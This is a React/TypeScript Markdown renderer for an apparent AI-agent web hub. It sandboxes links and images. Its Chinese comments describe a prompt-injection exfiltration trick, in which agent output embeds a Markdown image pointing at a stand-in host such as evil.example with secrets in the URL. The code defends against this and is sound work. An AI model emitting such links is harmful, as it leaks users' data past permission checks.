import { createContext, memo, useContext, useState, type ComponentProps, type ReactNode } from 'react'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import { ImageOff } from 'lucide-react'
import { useTranslation } from 'react-i18next'
import remarkGfm from 'remark-gfm'
import { ViewableImage } from '@/features/attachments/ui/ViewableImage'
import { LOCAL_SCHEME } from '@/features/files/localPaths'
import { AssistantContainer, AssistantMarker, CodexLink, RecommendedMark } from './AssistantMarker'
import { assistantMarkers, mayHaveMarkers } from './assistantMarkers'
import { CodeBlock } from './CodeBlock'

const remarkPlugins = [remarkGfm]

function langOf(className: string | undefined): string | undefined {
  const m = /language-([\w+-]+)/.exec(className ?? '')
  return m?.[1]
}

/** 浏览器自己就能显示、不会发请求的图片：内嵌的位图 `data:image/…` 和 `blob:`。（SVG 不放行。） */
const INLINE_IMAGE = /^(?:data:image\/(?:png|jpe?g|gif|webp|avif|bmp)[;,]|blob:)/i

/**
 * react-markdown 默认会把 data: / blob: 的 src 清空；图片的这两种形式放行，其余走默认清洗（拦掉 javascript: 等）。
 * `file:` URL 和 Windows 盘符路径（`C:\…`）也留下：会话消息把它们当节点上的本地路径处理（[`LocalFiles.absolutePaths`]）。
 * 它们**从不**原样成为 `href` / `src`：没有本地路径处理时，链接显示成文字，图片由 `classifyImage` 拦掉。
 */
function urlTransform(url: string, key: string, node: { tagName?: string }): string {
  if (key === 'src' && node.tagName === 'img' && INLINE_IMAGE.test(url)) return url
  if (LOCAL_SCHEME.test(url)) return url
  return defaultUrlTransform(url)
}

/** Codex 的应用内链接。只在助手消息里留下，交给 `CodexLink`，从不原样成为 `href`。 */
const CODEX_LINK = /^codex:\/\//i
const assistantUrlTransform: typeof urlTransform = (url, key, node) => (key === 'href' && CODEX_LINK.test(url) ? url : urlTransform(url, key, node))

/**
 * 这段内容在 Markdown 链接里（`[![图](a.png)](链接)`）：图片就不再包成「点了看大图」的按钮——按钮不能放进链接，点了也该照链接走。
 */
const InLinkContext = createContext(false)
export const useInMarkdownLink = (): boolean => useContext(InLinkContext)
const inLink = (children: ReactNode): ReactNode => <InLinkContext.Provider value>{children}</InLinkContext.Provider>

/** `data:image/png;…` 里的类型（下载时补扩展名用）；别的地址不知道类型。 */
function dataMime(src: string): string {
  return /^data:(image\/[a-z+.-]+)[;,]/i.exec(src)?.[1]?.toLowerCase() ?? ''
}

/** 看大图和下载时用的名字：alt，没有就取地址最后一段（`data:` 地址没有名字）。 */
function imageName(src: string, alt: string | undefined): string {
  if (alt) return alt
  if (src.startsWith('data:')) return 'image'
  return src.split(/[?#]/, 1)[0]?.split('/').pop() || 'image'
}

export type ImageSource = { kind: 'inline' } | { kind: 'static' } | { kind: 'remote'; host: string } | { kind: 'blocked' }

/**
 * 同源也不等于安全：`![](/x?d=<秘密>)` 不用点击就会把内容送到 hub（docs/spec/web.md § 4.6 消息流），`![](/assets/<秘密>)` 把数据放进路径里也一样。
 * 所以同源图片只直接加载 hub 自己下发的静态资源，并且收得很紧：
 * - 构建产物 `/assets/<文件名>`、图标目录 `/icons/<文件名>`：**只有一层**，文件名限 `[A-Za-z0-9._-]`、至多 `STATIC_NAME_MAX` 个字符
 *   （百分号编码、子目录、`@`、`~` 之类一律不放行——它们是往路径里塞数据的口子，构建产物的文件名里都没有）；
 * - 根目录下几个固定文件名；
 * - **不能带 query**（空的 `?` 也不行），不能带用户名 / 密码。
 * 其余同源路径和远程图片一样：占位 + 点击才加载。
 */
const STATIC_PREFIXES = ['/assets/', '/icons/']
const STATIC_FILES = new Set(['/favicon.svg', '/apple-touch-icon.png', '/icon-192.png', '/icon-512.png', '/icon-maskable-512.png'])
/** 静态文件名的字符集（Vite 的产物名是 `名字-哈希.扩展名`）。 */
const STATIC_NAME = /^[A-Za-z0-9._-]+$/
/** 静态文件名的长度上限：够放任何构建产物名，又不够往里面塞一段有用的数据。 */
export const STATIC_NAME_MAX = 128

function isStaticAsset(url: URL): boolean {
  if (url.href.includes('?') || url.username !== '' || url.password !== '') return false
  // `new URL` 已经把 `/assets/../x`、`%2e%2e` 之类规范化掉了，这里看到的是最终路径
  const path = url.pathname
  if (STATIC_FILES.has(path)) return true
  const prefix = STATIC_PREFIXES.find((p) => path.startsWith(p))
  if (!prefix) return false
  const name = path.slice(prefix.length)
  return name.length > 0 && name.length <= STATIC_NAME_MAX && STATIC_NAME.test(name) && name !== '.' && name !== '..'
}

/** 判断一个 Markdown 图片地址会不会让浏览器去访问 hub 的非静态路径或外部主机。 */
export function classifyImage(src: string, origin: string = location.origin): ImageSource {
  if (!src) return { kind: 'blocked' }
  if (INLINE_IMAGE.test(src)) return { kind: 'inline' }
  let url: URL
  try {
    url = new URL(src, origin)
  } catch {
    return { kind: 'blocked' }
  }
  if (url.protocol !== 'http:' && url.protocol !== 'https:') return { kind: 'blocked' }
  if (url.origin === origin && isStaticAsset(url)) return { kind: 'static' }
  return { kind: 'remote', host: url.host }
}

/**
 * Markdown 里的图片。agent 的输出可能被 prompt 注入，`![](https://evil.example/x?d=<秘密>)` 会让浏览器立刻发请求，
 * 绕过 daemon 的权限审批把数据送出去（docs/spec/web.md § 4.6 消息流；hub 的 CSP 见 docs/spec/hub.md § 2.1 安全头）。所以远程图片只显示一个占位按钮（带主机名），点了才加载；
 * 同源图片也一样，除非是 hub 自己的静态资源（见 `isStaticAsset`）。
 */
function MarkdownImage({ src, alt }: { src: string; alt?: string }) {
  const { t } = useTranslation()
  const linked = useInMarkdownLink()
  const [state, setState] = useState<'idle' | 'loaded' | 'failed'>('idle')
  const kind = classifyImage(src)
  if (kind.kind === 'blocked') return alt ? <span className="text-fg-subtle">{alt}</span> : null
  if (state === 'failed' && kind.kind === 'remote')
    // hub 的 CSP（img-src 'self' data: blob:）会拦掉远程图片：退回成一个普通链接，由用户自己决定要不要打开
    return (
      <a href={src} target="_blank" rel="noopener noreferrer" className="my-2 inline-flex max-w-full items-center gap-2 text-sm" data-testid="md-image-link">
        <ImageOff className="size-4 shrink-0" aria-hidden />
        <span className="min-w-0 truncate">{t('markdown.openImage', { host: kind.host })}</span>
      </a>
    )
  if (kind.kind === 'inline' || kind.kind === 'static' || state === 'loaded') {
    const img = (
      <img
        src={src}
        alt={alt ?? ''}
        loading="lazy"
        decoding="async"
        referrerPolicy="no-referrer"
        className="my-2 max-w-full rounded-md"
        onError={() => kind.kind === 'remote' && setState('failed')}
      />
    )
    // 远程图片不给看大图：CSP 本来就拦，大图里的下载也不能指向别的主机
    if (linked || kind.kind === 'remote') return img
    return (
      <ViewableImage image={{ url: src, name: imageName(src, alt), mime: dataMime(src) }} className="align-top" testId="md-image-open">
        {img}
      </ViewableImage>
    )
  }
  return (
    <button
      type="button"
      onClick={() => setState('loaded')}
      className="my-2 inline-flex max-w-full items-center gap-2 rounded-md border border-dashed border-border-strong bg-bg-subtle px-3 py-2 text-left text-sm text-fg-muted hover:bg-bg-hover"
      data-testid="md-image-placeholder"
      data-host={kind.host}
      title={t('markdown.imageHint')}
    >
      <ImageOff className="size-4 shrink-0" aria-hidden />
      <span className="min-w-0 truncate">{t('markdown.loadImage', { host: kind.host })}</span>
      {alt ? <span className="min-w-0 truncate text-fg-subtle">· {alt}</span> : null}
    </button>
  )
}

/**
 * 渲染的是节点上的某个文件（文件浏览，docs/spec/web.md § 4.7）时，文件里的相对图片和链接指向节点上的文件，不是 hub 上的地址：
 * 交给这里的回调，经 `fs.read` 取、在应用内跳转，浏览器不会拿相对地址去发请求。
 * 会话消息（§ 4.6「本地文件链接」）也用它：agent 写的路径同样指节点上的文件，那时 `absolutePaths` 为 true。
 */
export interface LocalFiles {
  /** 本地地址 → 节点上的路径；解析不了（走出项目目录、`#锚点`、项目外的绝对路径）返回 null。 */
  resolve: (url: string) => string | null
  /** 渲染一张节点上的图片。 */
  image: (path: string, alt: string | undefined) => ReactNode
  /** 渲染一个指向节点上文件或目录的链接。 */
  link: (path: string, children: ReactNode) => ReactNode
  /**
   * 会话消息：`/` 开头的绝对路径、`file:` URL、盘符路径也是本地地址（交给 `resolve`，按节点上的项目目录找），
   * 而不是 hub 上的地址。文件浏览里不开：那里 `/x` 相对项目目录。
   */
  absolutePaths?: boolean
  /** 本地地址解析不了时链接怎么显示；不给就是普通文字。 */
  unresolved?: (url: string, children: ReactNode) => ReactNode
}

/** 有协议（`https:`、`mailto:`、`data:`…）或 `//` 开头：不是相对地址。 */
const isAbsoluteUrl = (url: string): boolean => url.startsWith('//') || /^[a-z][a-z0-9+.-]*:/i.test(url)

/** 这个地址要不要交给 [`LocalFiles`]：相对地址总是；会话消息里还有绝对路径、`file:` 和盘符路径。 */
const isLocalUrl = (local: LocalFiles, url: string): boolean => !isAbsoluteUrl(url) || (local.absolutePaths === true && LOCAL_SCHEME.test(url))

/**
 * Markdown 渲染。原始 HTML 不会被解释：没有用 rehype-raw，react-markdown 把 HTML 节点当作文本转义输出
 * （刻意没开 `skipHtml`——那会把 `Vec<String>` 里的 `<String>` 当成标签吞掉）。
 * `streaming` 为 true 时代码块不高亮、末尾带闪烁光标。`local` 见 [`LocalFiles`]：只有渲染节点上的文件时才传，
 * 绝对地址（外部链接、远程图片、`data:`）的处理和消息里完全一样。
 * `assistant`：文字是 agent 的回复，里面的 Codex 标记显示成卡片（`assistantMarkers.ts`）。用户写的内容和文件不传。
 */
export const Markdown = memo(function Markdown({ text, streaming, local, assistant }: { text: string; streaming?: boolean; local?: LocalFiles; assistant?: boolean }) {
  const markers = assistant && mayHaveMarkers(text)
  return (
    <div className={streaming ? 'md stream-caret' : 'md'}>
      <ReactMarkdown
        remarkPlugins={markers ? [...remarkPlugins, assistantMarkers(text, !!streaming)] : remarkPlugins}
        urlTransform={assistant ? assistantUrlTransform : urlTransform}
        components={{
          mark: function MarkdownMarker({ node, children }) {
            const linked = useInMarkdownLink()
            const raw = node?.properties.dataMarker
            if (node?.properties.dataRecommended) return <RecommendedMark />
            return linked || typeof raw !== 'string' ? children : <AssistantMarker raw={raw} local={local} />
          },
          aside: ({ node, children }) => {
            const raw = node?.properties.dataMarker
            return typeof raw === 'string' ? <AssistantContainer raw={raw}>{children}</AssistantContainer> : <>{children}</>
          },
          a: ({ node: _n, ...props }: ComponentProps<'a'> & { node?: unknown }) => {
            if (assistant && typeof props.href === 'string' && CODEX_LINK.test(props.href)) return <CodexLink href={props.href}>{inLink(props.children)}</CodexLink>
            if (local && typeof props.href === 'string' && isLocalUrl(local, props.href)) {
              const path = local.resolve(props.href)
              if (path !== null) return local.link(path, inLink(props.children))
              return local.unresolved ? local.unresolved(props.href, inLink(props.children)) : <span>{props.children}</span>
            }
            // `file:` / 盘符路径没人处理：不能变成可点的 href
            if (typeof props.href === 'string' && LOCAL_SCHEME.test(props.href)) return <span>{props.children}</span>
            return (
              <a {...props} target="_blank" rel="noopener noreferrer">
                {inLink(props.children)}
              </a>
            )
          },
          img: ({ node: _n, src, alt }: ComponentProps<'img'> & { node?: unknown }) => {
            if (local && typeof src === 'string' && src !== '' && isLocalUrl(local, src)) {
              const path = local.resolve(src)
              return path === null ? alt ? <span className="text-fg-subtle">{alt}</span> : null : local.image(path, alt)
            }
            return <MarkdownImage src={typeof src === 'string' ? src : ''} alt={alt} />
          },
          pre: ({ children }) => <>{children}</>,
          code: ({ className, children, node: _n, ...props }: ComponentProps<'code'> & { node?: unknown }) => {
            const lang = langOf(className)
            const raw = String(children ?? '')
            if (lang || raw.includes('\n')) return <CodeBlock code={raw.replace(/\n$/, '')} lang={lang} streaming={streaming} />
            return (
              <code className={className} {...props}>
                {children}
              </code>
            )
          },
        }}
      >
        {text}
      </ReactMarkdown>
    </div>
  )
})
